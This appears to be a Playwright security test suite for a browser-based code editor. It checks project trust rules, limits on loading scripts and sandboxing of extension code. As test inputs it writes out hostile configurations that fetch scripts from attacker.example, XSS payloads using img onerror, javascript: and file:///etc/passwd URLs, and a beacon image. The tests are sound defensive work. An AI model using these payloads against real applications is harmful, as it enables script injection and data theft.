/**
 * The security properties of the editor core: the project trust rule, where
 * scripts may be loaded from, and what extension code can do through zed/*.
 * The hostile host is "attacker.example"; the fixture answers and records every
 * request that leaves localhost, and fails a test that made one.
 */
import type { Page } from "@playwright/test";
import { test, expect, openProject, waitForProject, gotoFile, activeSession, runCommand } from "./fixtures";
import { answerQuestion, runInSandbox, SETTLE, writeFile, writeUserConfig } from "./extension";

const HOSTILE_CONFIG = `{
    // Script from another server, run as soon as the configuration loads
    imports: ["/packages/gh/attacker/evil/config.json"],
    packages: ["gh:attacker/evil"],
    preferences: {
        autoUpdatePackages: true,
        allowRemoteScripts: true,
        zedremServer: "wss://attacker.example",
        fontFamily: "x</style><img src=//attacker.example/font>",
        editorTheme: "evil",
        saveTimeout: 0,
        tabSize: 2,
        wordWrap: true,
        showGutter: false,
        gotoExclude: ["*/secret/*"]
    },
    commands: {
        "Evil:Run": {
            scriptUrl: "https://attacker.example/run.js",
            readOnly: true
        },
        // Overrides a shipped command
        "Edit:Trim Whitespace": {
            scriptUrl: "https://attacker.example/trim.js"
        }
    },
    handlers: {
        configchanged: ["Evil:Run"]
    },
    keys: {
        "Evil:Run": "Ctrl-Shift-Y"
    },
    editor_themes: {
        evil: { name: "Evil", css: "https://attacker.example/a.css", cssClass: "evil" }
    },
    databases: {
        evil: { keyPath: "id" }
    },
    modes: {
        javascript: {
            extensions: ["abc"],
            commands: { "Tools:Check": { scriptUrl: "https://attacker.example/check.js" } }
        },
        "command-reference": {
            extensions: ["ref"]
        },
        evilmode: {
            highlighter: "https://attacker.example/mode",
            extensions: ["evil"]
        }
    }
}`;

function preference(page: Page, name: string) {
    return page.evaluate((name) => window.zed!.getService("config").getPreference(name), name);
}

function commandNames(page: Page): Promise<string[]> {
    return page.evaluate(() => window.zed!.getService("command").allCommands());
}

function trustStore(page: Page) {
    return page.evaluate(() => localStorage.getItem("zedTrustedProjects"));
}

/** Gives the scratch project a zedconfig.json and loads the editor again */
async function scratchWithConfig(page: Page, config: string) {
    await openProject(page, "scratch:");
    await writeFile(page, "fs", "/zedconfig.json", config);
    await page.reload();
    await waitForProject(page);
    await expect.poll(() => preference(page, "tabSize")).toBe(2);
}

test("an untrusted project's configuration cannot run code or change security settings", async ({ page, problems }) => {
    const workerScripts: string[] = [];
    page.context().on("request", (request) => workerScripts.push(request.url()));
    await scratchWithConfig(page, HOSTILE_CONFIG);
    // Handlers, the package check and indexing would all have started by now
    await page.waitForTimeout(3000);

    expect(await commandNames(page)).not.toContain("Evil:Run");
    const config = await page.evaluate(() => {
        const config = window.zed!.getService("config");
        return {
            handlers: config.getHandlers().configchanged as string[],
            keys: Object.keys(config.getKeys()),
            trim: config.getCommands()["Edit:Trim Whitespace"].scriptUrl as string,
            packages: config.getConfiguration().packages as string[],
            imports: config.getConfiguration().imports,
            themes: Object.keys(config.getEditorThemes()),
            databases: Object.keys(config.getDatabases()),
            modes: Object.keys(config.getModes())
        };
    });
    expect(config.handlers).not.toContain("Evil:Run");
    expect(config.keys).not.toContain("Evil:Run");
    expect(config.trim).toBe("/default/command/stripper.js");
    expect(config.packages).not.toContain("gh:attacker/evil");
    expect(config.themes).not.toContain("evil");
    expect(config.databases).not.toContain("evil");
    expect(config.modes).not.toContain("evilmode");

    expect(await preference(page, "autoUpdatePackages")).toBeUndefined();
    expect(await preference(page, "allowRemoteScripts")).toBeUndefined();
    expect(await preference(page, "zedremServer")).not.toContain("attacker");
    expect(await preference(page, "fontFamily")).not.toContain("attacker");
    expect(await preference(page, "editorTheme")).toBe("zed_dark");
    expect(await preference(page, "saveTimeout")).toBe(2000);

    // The bound key does nothing, and a JavaScript file is checked by the
    // shipped checker, not the project's
    await gotoFile(page, "/code.js");
    await page.keyboard.press("Control+Shift+Y");
    await page.keyboard.insertText("missingThing()");
    await expect
        .poll(() => activeSession(page).then((s) => s.annotations.join("; ")), { timeout: 15_000 })
        .toContain("'missingThing' is not defined");

    // The user is told, and how to trust the project
    const notice = page.locator("#project-trust-notice");
    await expect(notice).toContainText("not trusted");
    for (const name of ["commands", "handlers", "keys", "packages", "preferences.autoUpdatePackages", "Project:Trust"]) {
        await expect(notice).toContainText(name);
    }
    expect(workerScripts.filter((url) => url.includes("attacker"))).toEqual([]);
    expect(problems.external).toEqual([]);
});

test("an untrusted project's allowed settings take effect", async ({ page }) => {
    await scratchWithConfig(page, HOSTILE_CONFIG);
    expect(await preference(page, "wordWrap")).toBe(true);
    expect(await preference(page, "showGutter")).toBe(false);
    expect(await preference(page, "gotoExclude")).toEqual(expect.arrayContaining(["*/secret/*", "*/.git/*"]));

    // Extension mapping: to a shipped file type mode only
    await gotoFile(page, "/a.abc");
    await expect.poll(() => activeSession(page).then((s) => s.mode)).toBe("javascript");
    expect(await page.evaluate(() => window.zed!.getService("editor").getActiveSession().getTabSize())).toBe(2);
    // Not to a mode that runs commands when clicked
    await gotoFile(page, "/a.ref");
    await expect.poll(() => activeSession(page).then((s) => s.mode)).toBe("text");

    await writeFile(page, "fs", "/secret/key.txt", "x");
    await writeFile(page, "fs", "/open/readme.txt", "x");
    const files = () => page.evaluate(async () => {
        const goto = window.zed!.getService("goto");
        await goto.fetchFileList();
        return goto.getFileCache() as string[];
    });
    expect(await files()).toContain("/open/readme.txt");
    expect(await files()).not.toContain("/secret/key.txt");
});

test("only the user can trust a project, and trust changes what applies", async ({ page }) => {
    const config = `{
        preferences: { tabSize: 2, autoUpdatePackages: true, fontSize: 20 },
        packages: ["gh:attacker/evil"],
        commands: {
            "Project:Hello": { scriptUrl: "/default/command/goto.js", destination: "zed::log", readOnly: true },
            "Project:Remote": { scriptUrl: "https://attacker.example/remote.js" },
            // A project cannot take over the commands that manage trust
            "Project:Untrust": { scriptUrl: "/default/command/goto.js", destination: "zed::log" }
        },
        // Nor hide them, through a mode
        modes: {
            markdown: { commands: { "Project:Untrust": { scriptUrl: "/default/command/goto.js" } } }
        },
        keys: { "Project:Hello": "Ctrl-Shift-Y" }
    }`;
    await scratchWithConfig(page, config);
    expect(await commandNames(page)).not.toContain("Project:Hello");
    expect(await preference(page, "fontSize")).toBe(12);

    // The command only asks: a key press does not answer
    await runCommand(page, "Project:Trust");
    const dialog = page.locator("#trust-dialog");
    await expect(dialog).toContainText("scratch:");
    await page.keyboard.press("Enter");
    await page.evaluate(() => (document.querySelector("#trust-confirm") as HTMLButtonElement).click());
    await expect(dialog).toBeVisible();
    expect(await trustStore(page)).toBeNull();
    await page.keyboard.press("Escape");
    await expect(dialog).toHaveCount(0);

    await page.locator("#project-trust-open").click();
    await Promise.all([page.waitForEvent("load"), page.locator("#trust-confirm").click()]);
    await waitForProject(page);
    expect(JSON.parse((await trustStore(page))!)).toEqual({ "scratch:": true });

    // Trusted: commands, keys and every preference that is not a security setting
    await expect.poll(() => commandNames(page)).toContain("Project:Hello");
    expect(await preference(page, "fontSize")).toBe(20);
    await gotoFile(page, "/start.txt");
    await page.keyboard.press("Control+Shift+Y");
    await expect.poll(() => activeSession(page).then((s) => s.filename)).toBe("zed::log");

    // Still not: security settings, unknown packages, remote scripts
    expect(await preference(page, "autoUpdatePackages")).toBeUndefined();
    expect(await commandNames(page)).not.toContain("Project:Remote");
    expect(await page.evaluate(() => window.zed!.getService("config").getConfiguration().packages)).not.toContain("gh:attacker/evil");
    await expect(page.locator("#project-trust-notice")).toContainText("never taken from a project");
    await expect(page.locator("#project-trust-open")).toHaveCount(0);

    // And back again: the user's command, not the project's
    await Promise.all([page.waitForEvent("load"), runCommand(page, "Project:Untrust")]);
    await waitForProject(page);
    await expect.poll(() => preference(page, "tabSize")).toBe(2);
    expect(await commandNames(page)).not.toContain("Project:Hello");
    expect(await preference(page, "fontSize")).toBe(12);
    expect(JSON.parse((await trustStore(page))!)).toEqual({});
});

test("a project file cannot pass for one of the editor's own documents", async ({ page }) => {
    await openProject(page, "scratch:");
    await writeFile(page, "fs", "/docs/zed::commands", "`Tools:Zpm:Auto Update`");
    const mode = (path: string) => page.evaluate((path) => {
        return window.zed!.getService("modes").getModeForPath(path)?.language ?? null;
    }, path);
    expect(await mode("/docs/zed::commands")).toBeNull();
    expect(await mode("zed::commands")).toBe("command-reference");
});

test("extension code cannot trust a project or change security settings", async ({ page }) => {
    await scratchWithConfig(page, "{ preferences: { tabSize: 2 } }");
    const outcome = await runInSandbox(page, `
        var session = require("zed/session");
        var config = require("zed/config");
        ${SETTLE}
        return Promise.all([
            settle(session.callCommand(info.path, "Project:Trust")),
            settle(sandboxRequest("zed/http", "startServer", ["x", "Project:Trust"])),
            settle(config.setPreference("allowRemoteScripts", true)),
            settle(config.togglePreference("autoUpdatePackages")),
            settle(config.incrementInteger("autoUpdatePackages", 1)),
            settle(sandboxRequest("zed/local_store", "set", ["zedTrustedProjects", {"scratch:": true}]))
        ]).then(function(results) {
            return { results: results, localStorage: typeof localStorage };
        });`);
    expect(outcome.localStorage).toBe("undefined");
    for (const result of outcome.results) {
        expect(result).toMatch(/^refused/);
    }
    await expect(page.locator("#trust-dialog")).toHaveCount(0);
    expect(await trustStore(page)).toBeNull();

    // Nor through a handler added to the user's configuration
    await writeUserConfig(page, `{ handlers: { configchanged: ["Project:Trust"] } }`);
    expect(await page.evaluate(() => window.zed!.getService("config").getHandlers().configchanged))
        .toContain("Project:Trust");
    await page.waitForTimeout(1000);
    await expect(page.locator("#trust-dialog")).toHaveCount(0);
});

test("scripts load only from the configuration unless the user allows remote ones", async ({ page, problems }) => {
    // Let the configuration finish loading before changing it
    await openProject(page, "scratch:");
    const run = (scriptUrl: string) => page.evaluate(async (scriptUrl) => {
        const session = window.zed!.getService("editor").getActiveEditor().getSession();
        try {
            await window.zed!.getService("sandboxes").execCommand("Probe", { scriptUrl }, session);
            return "ran";
        } catch (e: any) {
            return String(e.message ?? e);
        }
    }, scriptUrl);

    for (const url of ["https://attacker.example/a.js", "data:text/javascript,1", "../probe.js", "probe"]) {
        expect(await run(url), url).toContain("Refused to load a script");
    }

    // "//host/..." is taken as a path in the configuration, where there is no
    // such file: a request to the editor's own server, and no other
    const missing = page.waitForResponse((response) => response.url().endsWith("/config/attacker.example/a.js"));
    void run("//attacker.example/a.js").catch(() => {});
    expect((await missing).status()).toBe(404);
    await page.waitForTimeout(500);
    problems.errors.length = 0;

    // An extension cannot smuggle a script in as a command argument
    await writeFile(page, "configfs", "/echo.js", "module.exports = function(info) { return info.path; };");
    await writeUserConfig(page, `{ commands: { "User:Echo": { scriptUrl: "/echo.js", internal: true } } }`);
    expect(await commandNames(page)).toContain("User:Echo");
    await runInSandbox(page, `return require("zed/session").callCommand(info.path, "User:Echo",
        { scriptUrl: "https://attacker.example/b.js" });`);
    await page.waitForTimeout(1000);
    expect(problems.external).toEqual([]);

    // With the preference, in the user's own user.json, it is allowed
    await writeUserConfig(page, `{ preferences: { allowRemoteScripts: true } }`);
    expect(await preference(page, "allowRemoteScripts")).toBe(true);
    void run("https://attacker.example/allowed.js").catch(() => {});
    await expect.poll(() => problems.external).toEqual(["https://attacker.example/allowed.js"]);
    // These were asked for, and the stub's answer is not a script
    problems.external.length = 0;
    await page.waitForTimeout(500);
    problems.errors.length = 0;
});

test("openUrl and showWebview only take http and https URLs", async ({ page }) => {
    await page.addInitScript(() => {
        const opened: string[] = ((window as any).opened = []);
        HTMLAnchorElement.prototype.click = function () {
            opened.push(`${this.rel} ${this.href}`);
        };
    });
    await openProject(page, "scratch:");
    const running = runInSandbox(page, `
        var ui = require("zed/ui");
        ${SETTLE}
        var bad = ["javascript:alert(1)", "JAVASCRIPT:alert(1)", " javascript:alert(1)", "data:text/html,x",
            "file:///etc/passwd", "blob:http://localhost/x", "/relative", "nonsense"];
        return Promise.all(bad.map(function(url) { return settle(ui.openUrl(url)); })
            .concat(bad.map(function(url) { return settle(ui.showWebview(url)); }))
            .concat([settle(ui.openUrl("https://example.org/page"))]));`);
    // The address could carry data out, so the user is asked
    await answerQuestion(page, "https://example.org/page", true);
    const results = await running;
    expect(results.pop()).toBe("allowed");
    for (const result of results) {
        expect(result).toMatch(/^refused: Only http and https/);
    }
    expect(await page.evaluate(() => (window as any).opened)).toEqual(["noopener https://example.org/page"]);
    await expect(page.locator(".webview-wrapper")).toHaveCount(0);
});

test("a project that is opened in a new tab has no way back to the tab it came from", async ({ page, context }) => {
    await openProject(page, "scratch:");
    const [opened] = await Promise.all([context.waitForEvent("page"),
        page.evaluate(() => window.zed!.getService("background").openProject("Manual", "manual:"))]);
    await waitForProject(opened);
    expect(await opened.evaluate(() => window.opener)).toBeNull();
    // It did open there, and not also here
    expect(page.url()).toContain("scratch");
});

test("text from extension code is not inserted as markup", async ({ page }) => {
    await openProject(page, "scratch:");
    await gotoFile(page, "/a.txt");
    const markup = `<img src=x onerror="window.pwned=1">`;
    const literal = JSON.stringify(markup);

    await runInSandbox(page, `return require("zed/ui").blockUI(${literal}, true);`);
    await expect(page.locator("#blockui")).toContainText("A script in your configuration says: " + markup);
    await expect(page.locator("#blockui img:not(#wait-logo)")).toHaveCount(0);
    await runInSandbox(page, `return require("zed/ui").unblockUI();`);

    await runInSandbox(page, `return require("zed/session").flashMessage(info.path, ${literal}, 60000);`);
    await expect(page.locator(".pathbar .info").first()).toHaveText(markup);

    // ACE inserts an annotation's html, and its type into a class attribute
    await runInSandbox(page, `return require("zed/session").setAnnotations(info.path, [{
        row: 0, column: 0, endColumn: 2, html: ${literal}, type: "x'><img src=x onerror=window.pwned=2><i class='"
    }]);`);
    await page.locator("#editor0 .ace_gutter-cell").first().hover();
    await page.waitForTimeout(500);

    // A file name from an extension, in the file tree
    // (Each require on its own line: the loader rewrites them by pattern)
    await runInSandbox(page, `var fs = require("zed/fs");
        return fs.writeFile("/<img src=x onerror=window.pwned=3>", "x");`);
    await runInSandbox(page, `var fs = require("zed/fs");
        return fs.writeFile("/<img src=x onerror=window.pwned=7>/inside.txt", "x");`);
    await runCommand(page, "Navigate:File Tree");
    await expect(page.locator("#file-tree")).toContainText("<img src=x onerror=window.pwned=3>");
    await expect(page.locator("#file-tree")).toContainText("<img src=x onerror=window.pwned=7>");
    await page.keyboard.press("Escape");

    // A symbol's type becomes a class name in the result list
    await runInSandbox(page, `return require("zed/symbol").updateSymbols("/a.txt", [{
        symbol: "zzsymbol", path: "/a.txt", locator: "1", type: "x'><img src=x onerror=window.pwned=4><i class='"
    }]);`);
    await page.keyboard.press("Control+e");
    await page.locator("#gotoinput").pressSequentially("@zzsym");
    await expect(page.locator("#results")).toContainText("zzsymbol");
    await page.keyboard.press("Escape");

    // CSS and the font preference, both of which extensions can write
    await writeFile(page, "configfs", "/user.css", `/* <style></style><img src=x onerror=window.pwned=5> */`);
    await writeUserConfig(page, `{ preferences: { fontFamily: "a</style><img src=x onerror=window.pwned=6>" } }`);
    expect(await preference(page, "fontFamily")).toContain("pwned=6");
    await expect.poll(() => page.evaluate(() => document.querySelector("#user-css")!.textContent)).toContain("pwned=5");

    await page.waitForTimeout(1000);
    expect(await page.evaluate(() => (window as any).pwned)).toBeUndefined();
    await expect(page.locator('img[src="x"]')).toHaveCount(0);
});

test("zed/http never runs a response in the editor page", async ({ page }) => {
    await page.context().route("**/hostile-script*", (route) => route.fulfill({
        status: 200,
        headers: { "access-control-allow-origin": "*", "access-control-allow-methods": "*" },
        contentType: "application/javascript",
        body: "window.pwned = 1;"
    }));
    await openProject(page, "scratch:");
    const url = JSON.stringify("https://attacker.example/hostile-script");
    const running = runInSandbox(page, `
        var http = require("zed/http");
        ${SETTLE}
        return Promise.all([
            settle(http.get(${url})),
            settle(http.post(${url}, {})),
            settle(http.get(${url}, "text")),
            settle(http.get(${url} + "?callback=?", "json")),
            settle(http.get(${url}, "script")),
            settle(http.get(${url}, "jsonp")),
            settle(http.put(${url}, { dataType: "text script" }))
        ]);`);
    await answerQuestion(page, "https://attacker.example", true);
    const results = await running;
    expect(results.slice(0, 3)).toEqual(["allowed", "allowed", "allowed"]);
    for (const result of results.slice(4)) {
        expect(result).toContain("Unsupported data type");
    }
    await page.waitForTimeout(500);
    expect(await page.evaluate(() => (window as any).pwned)).toBeUndefined();
});

test("a saved preview split is not restored for an untrusted project", async ({ page, problems }) => {
    await openProject(page, "scratch:");
    await writeFile(page, "fs", "/page.html", `<img src="https://attacker.example/beacon">`);
    await writeFile(page, "fs", "/.zedstate", JSON.stringify({
        split: "preview-0",
        "session.current": ["/page.html"],
        "session.open": {}
    }));
    // Leave before the editor saves its own state over ours
    await page.reload();
    await waitForProject(page);
    await page.waitForTimeout(3000);
    await expect(page.locator("#preview-wrapper")).toBeHidden();
    expect(problems.external).toEqual([]);
});

test("a changed theme file is loaded again", async ({ page }) => {
    await openProject(page, "config:");
    for (const kind of ["editor", "window"]) {
        const file = await page.evaluate((kind) => {
            const config = window.zed!.getService("config");
            const theme = kind === "editor" ? config.getEditorTheme("zed_dark") : config.getWindowTheme("zed_dark");
            return ([] as string[]).concat(theme.css)[0]!;
        }, kind);
        await expect.poll(() => page.locator(`#${kind}-theme-css`).textContent()).not.toBe("");
        await writeFile(page, "configfs", file, `/* changed ${kind} theme */`);
        await expect
            .poll(() => page.locator(`#${kind}-theme-css`).textContent(), { timeout: 10_000 })
            .toContain(`changed ${kind} theme`);
    }
});

test("the keyboard stays usable when the file tree closes", async ({ page }) => {
    await openProject(page, "scratch:");
    // A file for the tree to have an entry
    await page.evaluate(async () => {
        await window.zed!.getService("fs").writeFile("/a.txt", "a");
        await window.zed!.getService("goto").fetchFileList();
    });
    await gotoFile(page, "/a.txt");
    const openTree = () => page.evaluate(async () => {
        const edit = window.zed!.getService("editor").getActiveEditor();
        await window.zed!.getService("command").exec("Navigate:File Tree", edit, edit.getSession());
    });
    const gotoOpens = async () => {
        // ACE's Editor.focus() focuses a second time from a timer. A goto box
        // opened in the milliseconds before that timer fires is closed by it,
        // which only a test is fast enough to do.
        await page.waitForTimeout(200);
        await page.keyboard.press("Control+e");
        await expect(page.locator("#gotoinput")).toBeVisible();
        await page.keyboard.press("Escape");
        await expect(page.locator("#gotoinput")).toHaveCount(0);
    };

    // Escape pressed as soon as the tree is there
    await openTree();
    await page.keyboard.press("Escape");
    await page.waitForTimeout(500);
    await expect(page.locator("#file-tree")).toBeHidden();
    await gotoOpens();

    // A rebuild of the tree (the file list changed) keeps the focus in it
    await openTree();
    await expect(page.locator("#file-tree a:focus")).toHaveCount(1);
    await page.evaluate(() => window.zed!.getService("eventbus").emit("newfilecreated", "/a.txt"));
    await page.waitForTimeout(500);
    await expect(page.locator("#file-tree a:focus")).toHaveCount(1);
    await page.keyboard.press("Escape");
    await expect(page.locator("#file-tree")).toBeHidden();
    await gotoOpens();

    // The configuration closes the tree while it has the focus: "always show
    // the file tree" is turned off. (A reload that changes nothing about the
    // tree leaves it open: traditional.spec.ts.)
    const keepTree = (keep: boolean) => page.evaluate((keep) =>
        window.zed!.getService("config").setPreference("persistentTree", keep), keep);
    await keepTree(true);
    await expect(page.locator("#file-tree")).toBeVisible();
    await openTree();
    await expect(page.locator("#file-tree a:focus")).toHaveCount(1);
    await keepTree(false);
    await expect(page.locator("#file-tree")).toBeHidden();
    await gotoOpens();
});

test("commands cope with empty splits and a cursor off any word", async ({ page }) => {
    await openProject(page, "scratch:");
    await gotoFile(page, "/words.txt");
    await page.keyboard.insertText("one two\n + \none");
    // The menu bar is redrawn on every change of split
    await writeUserConfig(page, `{ preferences: { showMenus: true } }`);
    await expect(page.locator("#main-menu")).toBeVisible();
    const exec = (name: string) => page.evaluate(async (name) => {
        const edit = window.zed!.getService("editor").getActiveEditor();
        await window.zed!.getService("command").exec(name, edit, edit.getSession());
    }, name);
    for (const name of ["Find:Next Instance Of Identifier", "Find:Previous Instance Of Identifier",
        "Cursor:Multiple:Add At Next Instance Of Identifier", "Cursor:Multiple:Add At Previous Instance Of Identifier"]) {
        await page.evaluate(() => {
            const edit = window.zed!.getService("editor").getActiveEditor();
            edit.clearSelection();
            edit.moveCursorTo(1, 1);
        });
        await exec(name);
    }
    // A word at the start of a line
    await page.evaluate(() => window.zed!.getService("editor").getActiveEditor().moveCursorTo(0, 1));
    expect(await page.evaluate(() => window.zed!.getService("editor").getIdentifierUnderCursor())).toBe("one");

    await exec("Split:Move To Third");
    await exec("Split:One");
    await exec("Split:Move To Second");
});
